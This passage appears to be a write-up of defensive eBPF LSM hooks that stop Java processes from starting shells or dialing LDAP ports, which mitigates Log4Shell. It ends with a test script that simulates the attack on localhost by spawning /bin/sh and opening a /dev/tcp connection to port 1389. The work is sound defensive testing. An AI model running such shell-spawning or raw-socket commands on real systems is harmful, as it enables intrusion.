	__type(value, struct log4shell_event);
} events SEC(".maps");

static __always_inline struct log4shell_event *event_record(void)
{
	__u32 key = 0;

	return bpf_map_lookup_elem(&events, &key);
}

SEC("lsm/bprm_check_security")
int BPF_PROG(log4shell_block_exec, struct linux_binprm *bprm, int ret)
{
	struct log4shell_event *ev;
	char name[NAME_LEN] = {};

	if (ret)
		return ret;
	if (!task_is_java())
		return 0;
	if (!image_is_blocked(bprm, name, sizeof(name)))
		return 0;
	ev = event_record();
	if (ev) {
		__sync_fetch_and_add(&ev->exec_count, 1);
		copy_name(ev->last_image, name);
	}
	return -EACCES;
}

SEC("lsm/socket_connect")
int BPF_PROG(log4shell_block_connect, struct socket *sock,
	     struct sockaddr *address, int addrlen, int ret)
{
	struct log4shell_event *ev;
	__u32 port = 0, addr = 0;

	if (ret)
		return ret;
	if (!task_is_java())
		return 0;
	if (!connect_is_blocked(address, addrlen, &port, &addr))
		return 0;
	ev = event_record();
	if (ev) {
		__sync_fetch_and_add(&ev->connect_count, 1);
		ev->last_port = port;
		ev->last_addr = addr;
	}
	return -EACCES;
}
```

#### `test.sh`

```bash
#!/bin/bash
# Test script for the log4shell upatches, run in the shirudo test VM.
# Usage: test.sh log|block
set -u
MODE="${1:?usage: test.sh log|block}"

# A stand-in for the victim JVM: the comm of a copy of bash named java
# is "java", which is what the upatches match.
cp /bin/bash /tmp/java

r() { echo "--- $1"; shift; "$@" 2>&1; echo "rc=$?"; }

echo "=== mode: $MODE ==="

echo "--- attack 1: java starts /bin/sh (the RCE payload)"
/tmp/java -c '/bin/sh -c "id"; echo "shell rc=$?"' 2>&1

echo "--- attack 2: java dials LDAP port 1389 (the JNDI fetch)"
/tmp/java -c 'exec 3<>/dev/tcp/127.0.0.1/1389; echo "connect rc=$?"' 2>&1

echo "--- normal java 1: plain shell builtin, no exec, no connect"
/tmp/java -c 'echo "hello from $(echo not-actually-java) java"' 2>&1

echo "--- normal java 2: exec of an allowed binary (ls)"
/tmp/java -c 'ls / >/dev/null; echo "ls rc=$?"' 2>&1

echo "--- normal java 3: connect to an allowed port (22)"
/tmp/java -c 'exec 3<>/dev/tcp/127.0.0.1/22; echo "port 22 rc=$?"' 2>&1

echo "--- control: a non-java process starting /bin/sh (must always pass)"
/bin/bash -c '/bin/sh -c "id" >/dev/null; echo "control shell rc=$?"' 2>&1

echo "=== map contents ==="
shirudo-runtime upatch map "log4shell-$MODE" events
```
